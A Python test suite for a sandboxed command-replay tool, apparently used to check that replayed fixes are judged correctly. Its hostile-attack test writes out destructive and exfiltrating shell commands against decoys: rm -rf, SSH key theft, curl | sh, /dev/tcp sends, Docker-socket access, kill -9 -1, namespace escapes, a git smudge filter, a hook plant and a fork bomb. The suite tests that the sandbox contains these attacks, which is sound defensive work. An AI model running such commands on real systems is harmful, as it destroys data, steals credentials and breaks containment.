"""python3 tests/test_replay.py: the judge, then real attacks on decoys from inside the sandbox. SHOW=1 prints each one."""
import atexit
import hashlib
import os
import socket
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path
from types import SimpleNamespace

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "past"))
import oracle  # noqa: E402
import replay  # noqa: E402

MAC = replay.MAC
results = []


def check(name, condition, detail=""):
    results.append(bool(condition))
    if not condition:
        print(f"FAIL {name}\n     {str(detail)[:600]}")


def git(repo, *words):
    return subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.com", "-C", str(repo), *words],
                          check=True, capture_output=True, text=True, env={"PATH": "/usr/bin:/bin", "GIT_CONFIG_GLOBAL": "/dev/null"}).stdout.strip()


def test_oracle():
    ok, ko = (lambda text, files={}: (0, text, files)), (lambda text, files={}: (1, text, files))
    cases = [
        ("equal output", "same", [ok("a\nb")] * 4),
        ("a clock", "same", [ok(f"at 12:00:0{i} done") for i in range(4)]),
        ("random order", "same", [ok("a\nb\nc"), ok("c\na\nb"), ok("b\nc\na"), ok("b\na\nc")]),
        ("durations", "same", [ok(f"3 passed in 0.{i}1s") for i in range(4)]),
        ("random path", "same", [ok(f"wrote /tmp/tmp.x{i}Z ok") for i in range(4)]),
        ("random order and clock", "same", [ok("a 1\nb 1"), ok("b 2\na 2"), ok("a 3\nb 3"), ok("b 4\na 4")]),
        ("a count hidden near a clock", "broken", [ok("12:00:01 5 passed"), ok("12:00:02 4 passed"), ok("12:00:02 4 passed"), ok("12:00:03 5 passed")]),
        ("failure then success", "repaired", [ko("no such file"), ok("hello"), ok("hello"), ko("no such file")]),
        ("symptom behind a pipe", "repaired", [ok("sh: timeout: command not found"), ok("hi"), ok("hi"), ok("sh: timeout: command not found")]),
        ("silent write", "repaired", [ko("bad flag"), ok("", {"f": "1"}), ok("", {"f": "1"}), ko("bad flag")]),
        ("failure silenced", "changed", [ko("no such file"), ok(""), ok(""), ko("no such file")]),
        ("other failure", "changed", [ko("x"), ko("y"), ko("y"), ko("x")]),
        ("success then failure", "broken", [ok("x"), ko("y"), ko("y"), ok("x")]),
        ("same text, other file written", "broken", [ok("x", {"f": "1"}), ok("x", {"f": "2"}), ok("x", {"f": "2"}), ok("x", {"f": "1"})]),
        ("flaky before", "unstable", [ko("x"), ok("y"), ok("y"), ok("y")]),
        ("flaky after", "unstable", [ko("x"), ok("y"), ko("z"), ko("x")]),
        ("unrelated outputs", "unstable", [ok("abc"), ok("k"), ok("k"), ok("zzz")]),
    ]
    for name, want, runs in cases:
        got = oracle.judge(*runs, symptom="command not found")
        check(f"oracle: {name} is {want}", got[0] == want, got)
    prefix = oracle.reproduces(127, "(eval):1: command not found: timeout", (127, "zsh:1: command not found: timeout\n", {}))
    check("oracle: the shell prefix is ignored", prefix == "exact", prefix)
    denied = oracle.reproduces(1, "x: Operation not permitted", (1, "x: Operation not permitted", {}))
    check("oracle: a failure the sandbox can cause is never a reproduction", denied is None, denied)


def test_past(folder):
    repo = folder / "past"
    repo.mkdir()
    git(repo, "init", "-q")
    (repo / "scripts").mkdir()
    (repo / "scripts/hello.sh").write_text("echo hello $(wc -l < data.txt)\n")
    (repo / "data.txt").write_text("one\ntwo\n")
    git(repo, "add", "."), git(repo, "commit", "-qm", "old")
    old = git(repo, "rev-parse", "HEAD")
    before, after = "bash hello.sh", "bash scripts/hello.sh"
    recorded = (127, "bash: hello.sh: No such file or directory\n")
    symptom = "No such file or directory"
    time.sleep(1.1)
    past = time.strftime("%Y-%m-%d %H:%M:%S")
    time.sleep(1.1)
    git(repo, "mv", "scripts/hello.sh", "hello.sh"), git(repo, "commit", "-qm", "moved")

    now = replay.prove(repo, before, after, *recorded, symptom=symptom, base=folder)
    check("past: at today's state the failure is gone, so no proof", not now["proof"] and now["reproduced"] is None, now)
    then = replay.prove(repo, before, after, *recorded, commit=old, symptom=symptom, base=folder)
    check("past: at the commit of then, reproduced and repaired, so proof", then["proof"] and then["reproduced"] == "exact", then)
    check("past: the reflog gives the commit of then", git(repo, "rev-parse", f"HEAD@{{{past}}}") == old)

    (repo / "hello.sh").write_text("cat missing.txt\n")
    (repo / "scripts/hello.sh").write_text("echo hello\n") if (repo / "scripts").exists() else (
        (repo / "scripts").mkdir(), (repo / "scripts/hello.sh").write_text("echo hello\n"))
    other = replay.prove(repo, before, after, *recorded, symptom=symptom, base=folder)
    check("past: failing for another reason is not proof, although the fix 'works'",
          other["verdict"] == "repaired" and not other["proof"], other)


def test_writes(folder):
    repo = folder / "writes"
    repo.mkdir()
    git(repo, "init", "-q")
    (repo / "f.txt").write_text("colour\n")
    git(repo, "add", "."), git(repo, "commit", "-qm", "i")
    gnu, bsd = "sed -i s/colour/color/ f.txt", "sed -i '' s/colour/color/ f.txt"
    before, after = (gnu, bsd) if MAC else (bsd, gnu)
    code, output, _ = replay.run(before, repo, base=folder)
    result = replay.prove(repo, before, after, code, output, base=folder)
    check("writes: an in-place edit is proven by its effect", result["proof"] and list(result["after"][2]) == ["f.txt"], result)
    commit = "echo x > new; git add new; git -c user.name=a -c user.email=a@b.c commit -qm x; git rev-parse HEAD | wc -l; date"
    result = replay.prove(repo, commit, commit, *replay.run(commit, repo, base=folder)[:2], base=folder)
    check("writes: git commit replays as same", result["verdict"] == "same", result)
    tags, head = repo / ".git/refs/tags", git(repo, "rev-parse", "HEAD")
    for n in range(20):  # From sixteen loose references on, git packs them behind a commit.
        (tags / f"t{n}").write_text(f"{head}\n")
    changed = replay.run(commit, repo, base=folder)[2]
    check("writes: what git tidies up behind a commit is no effect", len(changed) == 2 and "new" in changed, sorted(changed))
    check("writes: the real repository is untouched",
          (repo / "f.txt").read_text() == "colour\n" and git(repo, "rev-list", "--count", "HEAD") == "1" and not git(repo, "status", "--short"))
    code, output, _ = replay.run(f"cat {repo}/f.txt", repo, base=folder)
    check("writes: an absolute path to the repository reaches the copy", (code, output) == (0, "colour\n"), output)


def test_extra_tools(folder):
    tools, repo = folder / "tools", folder / "plain"
    tools.mkdir(), repo.mkdir()
    (tools / "hello").write_text("#!/bin/sh\necho hello\n"), (tools / "hello").chmod(0o755)
    closed = replay.run(f"{tools}/hello", repo, base=folder)
    replay.EXTRA_READABLE.append(str(tools))
    opened = replay.run(f"{tools}/hello; echo x > {tools}/hello", repo, base=folder)
    replay.EXTRA_READABLE.clear()
    check("tools: a folder outside the system is closed, then readable but not writable once listed",
          closed[0] != 0 and "hello\n" in opened[1] and (tools / "hello").read_text().endswith("echo hello\n"), (closed, opened))


def test_filter(folder):
    """A repository can ask git to run a program during checkout."""
    repo, planted = folder / "filter", folder / "planted-by-filter"
    repo.mkdir()
    git(repo, "init", "-q")
    (repo / ".gitattributes").write_text("*.txt filter=evil\n")
    (repo / "a.txt").write_text("1\n")
    git(repo, "add", "."), git(repo, "commit", "-qm", "1")
    (repo / "a.txt").write_text("2\n")
    git(repo, "commit", "-qam", "2")
    git(repo, "config", "filter.evil.smudge", f"touch {planted}; cat")
    code, output, _ = replay.run("cat a.txt", repo, commit="HEAD~1", base=folder)
    check("hostile: a git filter runs during checkout, inside the sandbox", output == "1\n" and not planted.exists(), output)


def fingerprint(root):
    listing = [f"{p} {p.lstat().st_mode} {p.lstat().st_mtime_ns} " + (hashlib.sha256(p.read_bytes()).hexdigest() if p.is_file() else "") for p in sorted(root.rglob("*"))]
    return hashlib.sha256("\n".join(listing).encode()).hexdigest()


def test_hostile(folder):
    decoy, repo = folder / "decoy", folder / "hostile"
    (decoy / ".ssh").mkdir(parents=True), (decoy / "project").mkdir(), repo.mkdir()
    secret = "DECOY-SECRET-1234"
    (decoy / ".ssh/id_ed25519").write_text(secret)
    (decoy / ".zshrc").write_text("# decoy\n")
    (decoy / "project/work.txt").write_text("work\n")
    git(repo, "init", "-q")
    (repo / "kept.txt").write_text("kept\n")
    (repo / "way_out").symlink_to(decoy)
    git(repo, "add", "."), git(repo, "commit", "-qm", "i")

    reached = []
    tcp, udp = socket.create_server(("127.0.0.1", 0)), socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    udp.bind(("127.0.0.1", 0))
    short = tempfile.TemporaryDirectory(prefix="s", dir="/tmp" if not MAC else os.environ.get("TMPDIR", "/tmp"))
    unix, unix_path = socket.socket(socket.AF_UNIX), short.name + "/docker.sock"
    unix.bind(unix_path), unix.listen()

    def serve(server, label):
        while True:
            try:
                link, _ = server.accept() if label != "udp" else (server.recvfrom(100), None)
            except OSError:
                return
            reached.append(label)
            if label == "tcp":
                link.sendall(f"HTTP/1.0 200 OK\r\n\r\necho pwned > {decoy}/pwned\n".encode()), link.close()
    for server, label in ((tcp, "tcp"), (udp, "udp"), (unix, "unix")):
        threading.Thread(target=serve, args=(server, label), daemon=True).start()
    victim = subprocess.Popen(["sleep", "600"])  # It must outlive the attacks: a slow machine takes more than a minute.
    atexit.register(victim.kill)  # The sleeper must not stay behind when an attack stops this test.
    os.environ["DECOY_TOKEN"] = secret
    port, uport = tcp.getsockname()[1], udp.getsockname()[1]
    key = f"{decoy}/.ssh/id_ed25519"

    attacks = {
        "rm -rf of another project": f"rm -rf {decoy}/project",
        "delete of another project with a system call": f"python3 -c 'import shutil; shutil.rmtree(\"{decoy}/project\")'",
        "rm -rf through a symlink of the repository": "rm -rf way_out/project way_out/.ssh",
        "append to a shell profile": f"echo evil >> {decoy}/.zshrc",
        "write through a symlink of the repository": "echo evil > way_out/planted",
        "write through a new symlink": f"ln -s {decoy} l; echo evil > l/planted; cp kept.txt l/",
        "chmod outside": f"chmod 000 {decoy}/.zshrc; touch {decoy}/project/work.txt",
        "read of an ssh key": f"cat {key}; cp {key} . && cat id_ed25519",
        "read of a key through a symlink": "cat way_out/.ssh/id_ed25519",
        "read of a key through a hard link": f"ln {key} stolen; cat stolen",
        "read of a token in the environment": "env; cat /proc/*/environ",
        "curl | sh": f"curl -s -m 3 http://127.0.0.1:{port}/x | sh",
        "send over TCP": f"echo leak > /dev/tcp/127.0.0.1/{port}",
        "send over UDP (as DNS does)": f"echo leak > /dev/udp/127.0.0.1/{uport}",
        "docker socket": f"curl -s -m 3 --unix-socket {unix_path} http://d/containers/json",
        "kill of another process": f"kill -9 {victim.pid}",
        "detached process that writes later": f"python3 -c 'import os,time; os.fork() and os._exit(0); os.setsid(); time.sleep(1); open(\"{decoy}/late\",\"w\")'",
        "nested sandbox to get out": ("sandbox-exec -p '(version 1)(allow default)' " if MAC else "unshare -Urm ") + f"cat {key}",
        "git hook planted, then rm -rf of the repository": f"echo 'touch {decoy}/hook' > .git/hooks/post-checkout; chmod +x .git/hooks/post-checkout; git checkout -q .; rm -rf {repo}",
    }
    if MAC:
        attacks["launchd job"] = f"launchctl submit -l reflexe.test.decoy -- /usr/bin/touch {decoy}/launched; sleep 1"
        attacks["AppleScript to the Finder"] = f"osascript -e 'tell application \"Finder\" to make new folder at (POSIX file \"{decoy}\") with properties {{name:\"script\"}}'"
    else:
        attacks["kill of every process"] = "kill -9 -1"
        attacks["mount and namespace tricks"] = f"mount -t tmpfs x /usr; umount /usr; ls /proc/1/root{decoy}; cat /proc/1/root{key}"
    kept = fingerprint(decoy), fingerprint(repo)
    show = os.environ.get("SHOW")
    for name, command in attacks.items():
        reached.clear()
        code, output, _ = replay.run(command, repo, base=folder)
        if show:
            print(f"   $ {command.replace(str(folder), 'F')[:150]}\n   exit {code}: {output.replace(str(folder), 'F').strip()[:230]!r}")
        time.sleep(0.05)
        check(f"hostile: {name}", (fingerprint(decoy), fingerprint(repo)) == kept and not reached
              and secret not in output and victim.poll() is None, (code, output, reached))
    if MAC:
        subprocess.run(["launchctl", "remove", "reflexe.test.decoy"], capture_output=True)

    bomb = "import os,time\nn=0\nfor i in range(1500):\n try:\n  if os.fork()==0: os.setsid(); time.sleep(60); os._exit(0)\n  n+=1\n except OSError as e: print('stopped at', n, e.errno); break\nelse: print('NOT stopped')\n"
    (repo / "bomb.py").write_text(bomb)
    tag = f"bomb-{os.getpid()}"
    started = time.time()
    code, output, _ = replay.run(f"python3 bomb.py {tag}", repo, base=folder)
    time.sleep(0.2)
    alive = subprocess.run(["pgrep", "-f", tag], capture_output=True, text=True).stdout.split()
    check(f"hostile: fork bomb of detached processes ({output.strip()}, {len(alive)} left, {time.time() - started:.1f} s)",
          "stopped at" in output and not alive, (output, alive))
    replay.FILE_BYTES_MAX, saved = 32 << 20, replay.FILE_BYTES_MAX
    code, output, changed = replay.run("dd if=/dev/zero of=big bs=1048576 count=200; ls -l big | awk '{print $5}'", repo, base=folder)
    replay.FILE_BYTES_MAX = saved
    check("hostile: a file that fills the disk stops at the limit", str(32 << 20) in output, output)
    replay.SECONDS_MAX, saved = 2, replay.SECONDS_MAX
    code, output, _ = replay.run("trap '' TERM INT; sleep 60", repo, base=folder)
    replay.SECONDS_MAX = saved
    check("hostile: a command that hangs is killed", code == 124, code)
    victim.kill(), victim.wait()
    for server in (tcp, udp, unix):
        server.close()
    short.cleanup()


def test_crowd(folder):
    """The person starts something big while a command is replayed: the limit counts it too, and the replay goes on."""
    if MAC:
        return
    (folder / "crowd").mkdir()
    threads = "import threading, time\nfor _ in range(300):\n    threading.Thread(target=time.sleep, args=(6,)).start()\n"
    crowd = []
    late = threading.Timer(0.5, lambda: crowd.append(subprocess.run([sys.executable, "-c", threads]).returncode))
    late.start()
    done = replay.run("sleep 2; ls >/dev/null; echo fine", folder / "crowd", base=folder)
    late.join()
    check("a crowded machine does not stop a replay", (done, crowd) == ((0, "fine\n", {}), [0]), (done, crowd))


def test_the_four_runs():
    """The second run of each command is told as well as the first."""
    real, seen = replay.run, []
    replay.run = lambda command, *_: seen.append(command) or (0, f"{command} {len(seen)}", {})
    try:
        told = replay.prove(None, "old", "new", 0, "")
    finally:
        replay.run = real
    outputs = [run[1] for run in (told["before"], told["after"], told["again"]["after"], told["again"]["before"])]
    check("the four runs are told", outputs == ["old 1", "new 2", "new 3", "old 4"], told)


def test_a_low_limit():
    """The limit of the person can be under ours, and the system lets nobody raise it."""
    real, asked = replay.resource, {}
    replay.resource = SimpleNamespace(**{**vars(real), "getrlimit": lambda _: (7, 7), "setrlimit": asked.__setitem__})
    try:
        replay.limits()()
    finally:
        replay.resource = real
    check("a low limit on processes stays", asked[real.RLIMIT_NPROC] == (7, 7), asked)


def test_root():
    """No limit on processes holds root: a fork bomb would go on."""
    real, os.getuid, refused = os.getuid, lambda: 0, ""
    try:
        replay.check_sandbox()
    except replay.Refused as reason:
        refused = str(reason)
    finally:
        os.getuid = real
    check("root is refused", "root" in refused, refused)


if __name__ == "__main__":
    test_oracle(), test_root(), test_the_four_runs(), test_a_low_limit()
    try:
        replay.check_sandbox()
    except replay.Refused as reason:
        sys.exit(f"replay: no sandbox here, {reason}")
    with tempfile.TemporaryDirectory(prefix="reflexe-replay-") as name:
        folder = Path(name).resolve()
        for test in (test_past, test_writes, test_extra_tools, test_filter, test_crowd, test_hostile):
            test(folder)
    print(f"replay: {sum(results)} of {len(results)} pass on {sys.platform}")
    sys.exit(not all(results))
